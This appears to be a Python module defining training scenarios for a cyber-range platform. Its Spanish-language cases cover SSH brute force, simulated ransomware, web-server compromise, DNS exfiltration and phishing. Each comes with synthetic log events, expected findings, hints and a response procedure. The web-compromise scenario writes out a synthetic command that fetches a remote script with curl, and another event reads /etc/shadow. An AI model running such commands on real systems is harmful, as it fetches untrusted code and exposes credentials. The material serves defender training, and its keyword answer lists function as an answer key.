"""
Cyber Range scenario catalog — covers design-doc functions 172-175, 177,
842-849, 856-858, 862 (escenarios, objetivos, evidencias ocultas, pistas,
procedimiento recomendado).

Each scenario is data, not code: a title, a briefing, the synthetic events
it injects, the findings the trainee is expected to discover, hints that
cost points, and the procedure a good analyst would have followed. The
events are fed into the *real* RulesEngine from V5, so what you practise
against is the actual detection logic, not a mock-up.
"""
from __future__ import annotations

import time
from dataclasses import dataclass, field
from typing import Callable

from modules.lab import synthetic as syn
from modules.soc.log_source import LogEvent


@dataclass
class Finding:
    """Something the trainee has to spot. `keywords` is what we accept as an answer."""
    key: str
    prompt: str
    keywords: list[str]
    points: int = 10


@dataclass
class Scenario:
    key: str
    title: str
    difficulty: str          # "básico" | "intermedio" | "avanzado"
    briefing: str
    build_events: Callable[[float], list[LogEvent]]
    findings: list[Finding]
    hints: list[str] = field(default_factory=list)
    procedure: list[str] = field(default_factory=list)
    time_target_seconds: int = 300


def _brute_force(t0: float) -> list[LogEvent]:
    ev = syn.background_noise(6, t0)
    ev += syn.failed_logins(9, "192.0.2.13", "root", t0 + 10, spacing=2.0)
    ev += syn.successful_login("192.0.2.13", "root", t0 + 40)
    ev += syn.sudo_usage("root", "/usr/bin/cat /etc/shadow", t0 + 55)
    ev += syn.new_user_created("svc_helper", t0 + 70)
    return ev


def _ransomware(t0: float) -> list[LogEvent]:
    ev = syn.background_noise(5, t0)
    ev += syn.phishing_click("jdoe", "updates.example.com", t0 + 8)
    ev += syn.mass_file_activity(40, t0 + 30)
    ev += syn.ids_alert("Posible cifrado masivo de documentos", "192.0.2.77", t0 + 45)
    return ev


def _web_compromise(t0: float) -> list[LogEvent]:
    ev = syn.background_noise(5, t0)
    ev += syn.web_server_probe("198.51.100.42", t0 + 12)
    ev += syn.ids_alert("Intento de path traversal", "198.51.100.42", t0 + 25)
    ev += syn.sudo_usage("www-data", "/bin/bash -c 'curl http://192.0.2.13/x.sh'", t0 + 40)
    return ev


def _dns_exfil(t0: float) -> list[LogEvent]:
    ev = syn.background_noise(6, t0)
    ev += syn.dns_anomaly("tunnel.example.invalid", 25, t0 + 15)
    ev += syn.ids_alert("Volumen anómalo de consultas DNS", "192.0.2.13", t0 + 70)
    return ev


def _phishing(t0: float) -> list[LogEvent]:
    ev = syn.background_noise(4, t0)
    ev += syn.phishing_click("jdoe", "login-portal.example.com", t0 + 10)
    ev += syn.failed_logins(3, "198.51.100.9", "jdoe", t0 + 30, spacing=4.0)
    ev += syn.successful_login("198.51.100.9", "jdoe", t0 + 50)
    return ev


CATALOG: dict[str, Scenario] = {
    "brute_force": Scenario(
        key="brute_force",
        title="Fuerza bruta SSH con acceso conseguido",
        difficulty="básico",
        briefing="Un servidor Linux del laboratorio ha registrado actividad rara de madrugada. "
                 "Averigua qué pasó y hasta dónde llegó el atacante.",
        build_events=_brute_force,
        findings=[
            Finding("ip", "¿Desde qué IP vino el ataque?", ["192.0.2.13"], 15),
            Finding("tecnica", "¿Qué técnica se usó para entrar?", ["fuerza bruta", "brute", "diccionario"], 15),
            Finding("exito", "¿Consiguió entrar el atacante? (sí/no)", ["si", "sí", "yes"], 10),
            Finding("persistencia", "¿Qué hizo para mantener el acceso?", ["usuario", "cuenta", "svc_helper", "useradd"], 20),
        ],
        hints=[
            "Ordena los eventos por hora y fíjate en cuántos fallos vienen de la misma IP.",
            "Después de muchos fallos, mira si aparece algún 'Accepted password'.",
            "Revisa si se creó alguna cuenta nueva justo después del acceso.",
        ],
        procedure=[
            "Filtrar los intentos fallidos y agrupar por IP de origen.",
            "Comprobar si tras la ráfaga hay un acceso correcto desde esa misma IP.",
            "Buscar acciones posteriores del atacante: sudo, lectura de /etc/shadow, cuentas nuevas.",
            "Contener: bloquear la IP, deshabilitar la cuenta creada y rotar credenciales.",
        ],
        time_target_seconds=300,
    ),
    "ransomware": Scenario(
        key="ransomware",
        title="Comportamiento tipo ransomware (simulado)",
        difficulty="intermedio",
        briefing="Un puesto de trabajo ha empezado a modificar documentos en masa. "
                 "Ningún archivo real se toca: son eventos sintéticos. Determina el origen y el alcance.",
        build_events=_ransomware,
        findings=[
            Finding("vector", "¿Cuál fue el vector de entrada probable?", ["phishing", "correo", "enlace", "url", "proxy"], 20),
            Finding("usuario", "¿Qué usuario está implicado?", ["jdoe"], 10),
            Finding("indicador", "¿Qué indicador delata el cifrado?", ["locked", "extension", "extensión", "masivo", "renombr"], 20),
            Finding("accion", "¿Cuál es la primera acción de contención?", ["aislar", "desconect", "red", "apagar"], 20),
        ],
        hints=[
            "Empieza por el evento más antiguo que no sea ruido de fondo.",
            "Mira la extensión de los archivos afectados.",
            "Contener no es investigar: lo primero es cortar la propagación.",
        ],
        procedure=[
            "Identificar el primer evento sospechoso (clic en enlace externo).",
            "Medir el alcance: cuántos archivos y en qué rutas.",
            "Aislar el equipo de la red antes de seguir analizando.",
            "Recuperar desde la última copia verificada y documentar el incidente.",
        ],
        time_target_seconds=420,
    ),
    "web_compromise": Scenario(
        key="web_compromise",
        title="Servidor web sondeado y comprometido",
        difficulty="intermedio",
        briefing="El servidor web del laboratorio registra peticiones extrañas seguidas de actividad del usuario www-data.",
        build_events=_web_compromise,
        findings=[
            Finding("ip", "¿IP del atacante?", ["198.51.100.42"], 15),
            Finding("tecnica", "¿Qué buscaba en las primeras peticiones?", ["path traversal", "traversal", "passwd", "rutas", "fichero"], 20),
            Finding("post", "¿Qué indica que logró ejecución?", ["www-data", "sudo", "curl", "descarga", "script"], 25),
        ],
        hints=[
            "Fíjate en los códigos de respuesta y en las rutas solicitadas.",
            "Un servidor web no debería lanzar curl por su cuenta.",
        ],
        procedure=[
            "Revisar los logs de acceso buscando rutas fuera de lo normal.",
            "Correlacionar con alertas del IDS en la misma ventana temporal.",
            "Comprobar si el usuario del servicio ejecutó comandos.",
            "Aislar, preservar evidencias y revisar el código expuesto.",
        ],
        time_target_seconds=420,
    ),
    "dns_exfil": Scenario(
        key="dns_exfil",
        title="Consultas DNS anómalas",
        difficulty="avanzado",
        briefing="Un equipo genera un patrón de consultas DNS que no encaja con su uso habitual.",
        build_events=_dns_exfil,
        findings=[
            Finding("dominio", "¿Qué dominio se consulta repetidamente?", ["tunnel.example.invalid", "tunnel", "example.invalid"], 20),
            Finding("patron", "¿Qué tiene de raro el patrón?", ["subdominio", "aleatorio", "volumen", "muchas", "cantidad"], 25),
            Finding("hipotesis", "¿Qué técnica sugiere?", ["exfiltra", "tunel", "túnel", "dns tunneling", "canal"], 25),
        ],
        hints=[
            "Cuenta cuántas consultas van al mismo dominio base.",
            "Mira la parte izquierda del nombre: ¿parece un subdominio normal?",
        ],
        procedure=[
            "Agrupar consultas DNS por dominio base y contar volumen.",
            "Analizar la entropía de los subdominios.",
            "Bloquear el dominio y revisar qué proceso genera las consultas.",
        ],
        time_target_seconds=480,
    ),
    "phishing": Scenario(
        key="phishing",
        title="Cuenta comprometida tras phishing",
        difficulty="básico",
        briefing="Un usuario ha recibido un correo sospechoso. Comprueba si la cuenta se ha visto comprometida.",
        build_events=_phishing,
        findings=[
            Finding("dominio", "¿A qué dominio accedió el usuario?", ["login-portal.example.com", "login-portal"], 15),
            Finding("resultado", "¿Terminó comprometida la cuenta? (sí/no)", ["si", "sí", "yes"], 15),
            Finding("evidencia", "¿Qué lo demuestra?", ["accepted", "acceso correcto", "inicio de sesión", "login", "198.51.100.9"], 20),
        ],
        hints=[
            "Sigue al usuario jdoe por todos los eventos.",
            "Compara la IP de los intentos con la del acceso que sí funcionó.",
        ],
        procedure=[
            "Localizar el clic en el enlace externo en los logs del proxy.",
            "Buscar autenticaciones del mismo usuario justo después.",
            "Forzar cambio de contraseña y revisar sesiones activas.",
        ],
        time_target_seconds=240,
    ),
}


def list_scenarios() -> list[dict]:
    return [
        {"key": s.key, "title": s.title, "difficulty": s.difficulty,
         "objectives": len(s.findings), "max_points": sum(f.points for f in s.findings)}
        for s in CATALOG.values()
    ]
